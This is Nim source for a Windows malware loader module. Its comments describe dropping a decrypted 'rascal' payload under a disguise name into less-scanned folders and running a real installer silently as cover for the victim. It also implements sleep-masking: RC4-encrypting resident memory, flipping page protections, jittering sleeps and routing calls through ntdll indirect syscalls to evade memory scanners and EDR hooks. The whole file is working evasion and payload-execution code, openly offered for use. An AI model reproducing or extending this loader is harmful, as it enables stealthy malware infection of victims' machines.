## winexec.nim — Windows execution + sleep-masking for the recovered rascal.
##
## WINDOWS-ONLY. Compiled via mingw cross-compile (see build.sh). The build host
## (darwin/arm64) cannot run a Windows PE and Wine is unavailable, so it is only
## compile-/symbol-verified HERE — but execViaTempProcess has been detonated once
## on a Windows 11 ARM64 VM under x64 emulation (loader exit 0, payload marker
## written). That live run caught the zeroMem bug below. sleepMask is still
## compile-verified only (no resident-payload variant exercises it yet).
##
## Win32 types/procs are imported through <windows.h> (importc+header), so the
## mingw C compiler supplies the real struct layouts and sizes — the loader does
## not hand-roll x64 struct offsets.

when not defined(windows):
  {.error: "winexec is windows-only — build with -d:mingw --os:windows".}

import std/os
import ./rc4

# Loader-owned indirect syscalls (Hell's/Halo's Gate) are opt-in. When built with
# -d:indirectSyscalls the sleep-mask routes its OWN VirtualProtect/VirtualAlloc
# through ntdll syscall gadgets instead of the hookable Win32 wrappers. Compiled
# in only when requested so the default artifact is unchanged.
when defined(indirectSyscalls):
  import ./syscalls

type
  STARTUPINFOA {.importc: "STARTUPINFOA", header: "<windows.h>", bycopy.} = object
    cb: int32
    dwFlags: uint32      ## STARTF_* — set STARTF_USESHOWWINDOW to honor wShowWindow
    wShowWindow: uint16  ## SW_HIDE / SW_SHOW when dwFlags has STARTF_USESHOWWINDOW
  PROCESS_INFORMATION {.importc: "PROCESS_INFORMATION", header: "<windows.h>", bycopy.} = object
    hProcess: pointer
    hThread: pointer
    dwProcessId: int32
    dwThreadId: int32

proc CreateProcessA(
  lpApplicationName: cstring,
  lpCommandLine: cstring,
  lpProcessAttributes: pointer,
  lpThreadAttributes: pointer,
  bInheritHandles: int32,
  dwCreationFlags: uint32,
  lpEnvironment: pointer,
  lpCurrentDirectory: cstring,
  lpStartupInfo: ptr STARTUPINFOA,
  lpProcessInformation: ptr PROCESS_INFORMATION
): int32 {.importc, stdcall, header: "<windows.h>".}

proc CloseHandle(h: pointer): int32 {.importc, stdcall, header: "<windows.h>".}

proc WaitForSingleObject(hHandle: pointer, dwMilliseconds: uint32): uint32
  {.importc, stdcall, header: "<windows.h>".}

# lpExitCode is LPDWORD (== `unsigned long *` in mingw); use culong so the
# generated C pointer type matches (gcc 14 makes an int*/long* mismatch an error).
proc GetExitCodeProcess(hProcess: pointer, lpExitCode: ptr culong): int32
  {.importc, stdcall, header: "<windows.h>".}

proc VirtualAlloc(lpAddress: pointer, dwSize: csize_t,
  flAllocationType: uint32, flProtect: uint32): pointer
  {.importc, stdcall, header: "<windows.h>".}

proc VirtualProtect(lpAddress: pointer, dwSize: csize_t,
  flNewProtect: uint32, lpflOldProtect: ptr culong): int32
  {.importc, stdcall, header: "<windows.h>".}

proc Sleep(dwMilliseconds: uint32) {.importc, stdcall, header: "<windows.h>".}

proc GetTickCount(): uint32 {.importc, stdcall, header: "<windows.h>".}
proc GetTickCountSafe(): uint32 = GetTickCount()

const
  MEM_COMMIT   = 0x1000'u32
  MEM_RESERVE  = 0x2000'u32
  PAGE_READWRITE = 0x04'u32
  PAGE_NOACCESS  = 0x01'u32
  PAGE_EXECUTE_READ = 0x20'u32
  STARTF_USESHOWWINDOW = 0x00000001'u32
  SW_HIDE = 0'u16
  INFINITE = 0xFFFFFFFF'u32

## maskProtect changes a region's protection. When the loader is built with
## -d:indirectSyscalls it routes through the ntdll syscall gadget (RIP stays in
## ntdll, no hookable VirtualProtect frame); otherwise it uses the classic
## Win32 wrapper. Same observable effect either way — the difference is the call
## path a user-land hook / stack-walk detector sees.
proc maskProtect(region: pointer, size: int, newProt: uint32): bool =
  when defined(indirectSyscalls):
    if ntProtect(region, size, newProt):
      return true
    # Fall through to the wrapper if the syscall engine failed to resolve.
  var old: culong
  VirtualProtect(region, csize_t(size), newProt, addr old) != 0

## execViaTempProcess is the plan's low-risk "variant (a)": drop the decrypted
## rascal .exe and CreateProcess it. Robust and Go-runtime-safe (unlike
## reflective-PE-from-scratch of a Go binary).
##
## HONEST REST-GAP: this writes the plaintext payload to disk (violates the
## "plaintext only in memory" ideal — P4). In-memory execution (process
## ghosting via bof-src/ghosting, or a c-shared DLL variant) is the documented
## follow-up in docs/NIM_LOADER_BLUEPRINT.md phase B3/E1. The temp file is
## deleted after the child starts, but a race/forensics window remains.
##
## deleteAfter defaults to true (the rascal drop is transient). The wrapper mode
## (kitgen --installer-mode wrap) reuses this to launch the operator's REAL
## installer with deleteAfter = false: a legitimate setup binary vanishing from
## %TEMP% is itself anomalous, and multi-stage installers (MSI extraction, child
## setup processes) may still need the file on disk after CreateProcess returns.
##
## dropDir overrides the drop directory (empty = the Windows temp dir). kitgen
## --rascal-drop-dir bakes it so the rascal lands in a plausible, less-scanned
## location (e.g. a per-app cache under %ProgramData%) instead of %TEMP%.
proc execViaTempProcess*(payload: seq[byte], disguiseName: string,
                         deleteAfter = true, dropDir = ""): bool =
  var baseDir = if dropDir.len > 0: dropDir else: getTempDir()
  if dropDir.len > 0:
    try: createDir(baseDir)
    except CatchableError: discard
  let tmp = baseDir / disguiseName
  writeFile(tmp, cast[string](payload))
  # CRITICAL: these are importc C structs. Nim's object constructor sets only the
  # fields we declared and emits a bare `STARTUPINFOA si;` — the C fields Nim does
  # not know about (lpDesktop, lpTitle, dwFlags, hStdInput/Output/Error, ...) stay
  # as stack garbage, and CreateProcessA dereferences them -> SIGSEGV. Zero the
  # full C-sized struct first, THEN set cb. (Root cause of the first live crash;
  # caught only by detonation, never by compile-verification.)
  var si: STARTUPINFOA
  var pi: PROCESS_INFORMATION
  zeroMem(addr si, sizeof(STARTUPINFOA))
  zeroMem(addr pi, sizeof(PROCESS_INFORMATION))
  si.cb = int32(sizeof(STARTUPINFOA))
  let ok = CreateProcessA(cstring(tmp), nil, nil, nil, 0, 0, nil, nil,
                          addr si, addr pi)
  if ok != 0:
    discard CloseHandle(pi.hThread)
    discard CloseHandle(pi.hProcess)
  # Best-effort cleanup once the child has an open handle to its image.
  if deleteAfter:
    try: removeFile(tmp)
    except CatchableError: discard
  result = ok != 0

## runInstaller drops + launches the operator's REAL installer for wrapper mode
## (kitgen --installer-mode wrap). It is a richer sibling of execViaTempProcess:
##   - dropDir: write the installer here instead of the temp dir (empty = temp).
##   - args:    command-line args passed to the installer (e.g. silent-install
##              /S /quiet /norestart) so the cover install can run non-interactively.
##   - hidden:  start with a hidden window (STARTF_USESHOWWINDOW+SW_HIDE) — pair
##              with silent args; default is visible (the legitimacy the victim expects).
##   - wait:    block until the installer exits and return its exit code (else -1).
## The installer file is intentionally NOT deleted (a legit installer vanishing is
## itself an IOC, and multi-stage setups keep reading it). Returns the exit code
## when wait=true, 0 on a successful non-waited launch, or -1 if the launch failed.
proc runInstaller*(payload: seq[byte], dropName, dropDir, args: string,
                   hidden, wait: bool): int =
  var baseDir = if dropDir.len > 0: dropDir else: getTempDir()
  if dropDir.len > 0:
    try: createDir(baseDir)
    except CatchableError: discard
  let tmp = baseDir / dropName
  try: writeFile(tmp, cast[string](payload))
  except CatchableError: return -1
  var si: STARTUPINFOA
  var pi: PROCESS_INFORMATION
  zeroMem(addr si, sizeof(STARTUPINFOA))
  zeroMem(addr pi, sizeof(PROCESS_INFORMATION))
  si.cb = int32(sizeof(STARTUPINFOA))
  if hidden:
    si.dwFlags = STARTF_USESHOWWINDOW
    si.wShowWindow = SW_HIDE
  # lpApplicationName carries the real path; lpCommandLine becomes the child's
  # command line (its argv[0] by convention is the quoted exe, then the args).
  var cmdline = "\"" & tmp & "\""
  if args.len > 0:
    cmdline.add(" " & args)
  let ok = CreateProcessA(cstring(tmp), cstring(cmdline), nil, nil, 0, 0, nil,
                          nil, addr si, addr pi)
  if ok == 0:
    return -1
  discard CloseHandle(pi.hThread)
  result = 0
  if wait:
    discard WaitForSingleObject(pi.hProcess, INFINITE)
    var ec: culong = 0
    if GetExitCodeProcess(pi.hProcess, addr ec) != 0:
      result = int(ec)
    else:
      result = -1
  discard CloseHandle(pi.hProcess)

## sleepMask demonstrates the plan's sleep-masking primitive: RC4 the resident
## buffer in place, flip its page to PAGE_NOACCESS for the sleep, then restore
## RW and decrypt again. Keeps sensitive bytes unreadable and non-executable
## during idle so a memory scanner that walks private RX/RW regions mid-sleep
## finds ciphertext behind a no-access guard.
##
## UNVERIFIED AT RUNTIME (see module header). Provided as a compile-verified
## reusable primitive; a resident in-memory payload variant would call it.
proc sleepMask*(region: pointer, size: int, key: openArray[byte], ms: uint32) =
  if region == nil or size <= 0:
    Sleep(ms)
    return
  let bytes = cast[ptr UncheckedArray[byte]](region)
  # Encrypt in place.
  let enc = rc4Crypt(toOpenArray(bytes, 0, size - 1), key)
  copyMem(region, unsafeAddr enc[0], size)
  discard maskProtect(region, size, PAGE_NOACCESS)
  Sleep(ms)
  discard maskProtect(region, size, PAGE_READWRITE)
  # Decrypt in place (RC4 is symmetric).
  let dec = rc4Crypt(toOpenArray(bytes, 0, size - 1), key)
  copyMem(region, unsafeAddr dec[0], size)

## sleepMaskEx is the hardened variant. Three improvements over sleepMask, all
## aimed at a memory scanner that samples the region during idle:
##   1. FLUCTUATION: the region is assumed to normally live as RX (executable
##      code). During the mask it is demoted to RW, RC4'd, then flipped to
##      PAGE_NOACCESS — so at NO point during sleep is it both readable AND its
##      real bytes. On wake it is decrypted and restored to PAGE_EXECUTE_READ,
##      never transiting RWX (matches the "no RWX" posture).
##   2. JITTERED CHUNKING: the sleep is split into randomised sub-intervals, so a
##      scanner cannot rely on a single fixed unreadable window and the wake time
##      is not a round number.
##   3. INDIRECT SYSCALLS: every protection flip goes through maskProtect, i.e.
##      the ntdll gadget when -d:indirectSyscalls is set.
##
## HONESTY: like sleepMask this is COMPILE-VERIFIED ONLY — no resident-payload
## variant exercises it at runtime yet, and it masks ONLY the region it is handed
## (the Go rascal runs as a separate process and is untouched). `chunks` clamps
## to [1,16]; the jitter is a coarse LCG seeded from the region address + tick,
## adequate for smearing the window, NOT a CSPRNG.
proc sleepMaskEx*(region: pointer, size: int, key: openArray[byte],
                  ms: uint32, chunks: int = 4, wasExecutable = true) =
  if region == nil or size <= 0:
    Sleep(ms)
    return
  let bytes = cast[ptr UncheckedArray[byte]](region)
  # Demote RX→RW so we can rewrite bytes, then encrypt in place.
  discard maskProtect(region, size, PAGE_READWRITE)
  let enc = rc4Crypt(toOpenArray(bytes, 0, size - 1), key)
  copyMem(region, unsafeAddr enc[0], size)
  discard maskProtect(region, size, PAGE_NOACCESS)

  # Jittered chunking: coarse LCG, seeded without a CSPRNG (compile-verified use).
  let n = max(1, min(chunks, 16))
  var seed = uint32(cast[uint](region)) xor GetTickCountSafe()
  var remaining = ms
  for i in 0 ..< n:
    seed = seed * 1664525'u32 + 1013904223'u32       # Numerical-Recipes LCG
    let slice = if i == n - 1: remaining
                else:
                  let base = ms div uint32(n)
                  let jit = if base > 0: seed mod max(1'u32, base div 2) else: 0'u32
                  min(remaining, base + jit)
    if slice > 0'u32:
      Sleep(slice)
      remaining = if remaining > slice: remaining - slice else: 0'u32

  # Wake: RW to decrypt, then restore to the region's real posture.
  discard maskProtect(region, size, PAGE_READWRITE)
  let dec = rc4Crypt(toOpenArray(bytes, 0, size - 1), key)
  copyMem(region, unsafeAddr dec[0], size)
  if wasExecutable:
    discard maskProtect(region, size, PAGE_EXECUTE_READ)

## allocRW commits a PAGE_READWRITE region — the resident buffer sleepMask would
## guard. Exposed so a future in-memory-resident variant has an allocation that
## never transits RWX (RW now, RX-on-execute later), matching the plan's
## "no RWX" note. With -d:indirectSyscalls the commit goes through the ntdll
## syscall gadget (NtAllocateVirtualMemory) instead of VirtualAlloc.
proc allocRW*(size: int): pointer =
  when defined(indirectSyscalls):
    let p = ntAllocRW(size)
    if p != nil:
      return p
  VirtualAlloc(nil, csize_t(size), MEM_COMMIT or MEM_RESERVE, PAGE_READWRITE)
